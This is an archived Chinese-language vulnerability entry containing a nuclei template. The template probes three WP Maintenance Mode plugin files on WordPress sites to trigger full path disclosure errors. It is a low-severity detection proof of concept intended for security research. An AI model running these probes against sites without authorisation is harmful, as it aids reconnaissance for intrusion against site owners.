---
title: 'wp-maintenance-mode-fpd: WordPress WP Maintenance Mode - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress WP Maintenance Mode
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-maintenance-mode-fpd.yaml
biupoc_url: https://poc.biu.life/ti/Al7DY8hWWAIzbItVeZ2dfLZKqyryvL5ZOuY8T6fAUGzSDUCxKQbkfhDtnlIn1TD_s4S8IT6l7Pa441OEC5BNS-FBqadEUUdMtL67NijIT8KT75qhiW96P_IeTsQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-maintenance-mode-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-maintenance-mode-fpd.yaml
- https://cve.imfht.com/poc_detail/ec9897d092b5bfc3317fdedc6511224791049dfb
---

# wp-maintenance-mode-fpd: WordPress WP Maintenance Mode - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Al7DY8hWWAIzbItVeZ2dfLZKqyryvL5ZOuY8T6fAUGzSDUCxKQbkfhDtnlIn1TD_s4S8IT6l7Pa441OEC5BNS-FBqadEUUdMtL67NijIT8KT75qhiW96P_IeTsQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress WP Maintenance Mode
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress WP Maintenance Mode plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-maintenance-mode-fpd

info:
  name: WordPress WP Maintenance Mode - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress WP Maintenance Mode plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/wp-maintenance-mode/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: wp-maintenance-mode
    framework: wordpress
    fofa-query: body="/wp-content/plugins/wp-maintenance-mode/"
  tags: wp,wordpress,wp-plugin,fpd,maintenance-mode,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wp-maintenance-mode/includes/classes/class-wp-maintenance-mode.php"
      - "{{BaseURL}}/wp-content/plugins/wp-maintenance-mode/includes/classes/class-wp-maintenance-mode-admin.php"
      - "{{BaseURL}}/wp-content/plugins/wp-maintenance-mode/views/maintenance.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Fatal error'
          - 'wp-maintenance-mode'
          - 'Uncaught Error:'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022043e8b49c51d87701c0bc6493e7f09e2eaecb616e453c819dc39f4783e30eff25022100e90fb45410c6ab6a0bfb60e74d2b51ede18b896ece73b9227782bca7e2b7fd26:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-maintenance-mode-fpd-wordpress-wp-maintenance-mode-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-maintenance-mode-fpd-wordpress-wp-maintenance-mode-full-path-disclosure.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-maintenance-mode-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-maintenance-mode-fpd.yaml
- https://cve.imfht.com/poc_detail/ec9897d092b5bfc3317fdedc6511224791049dfb
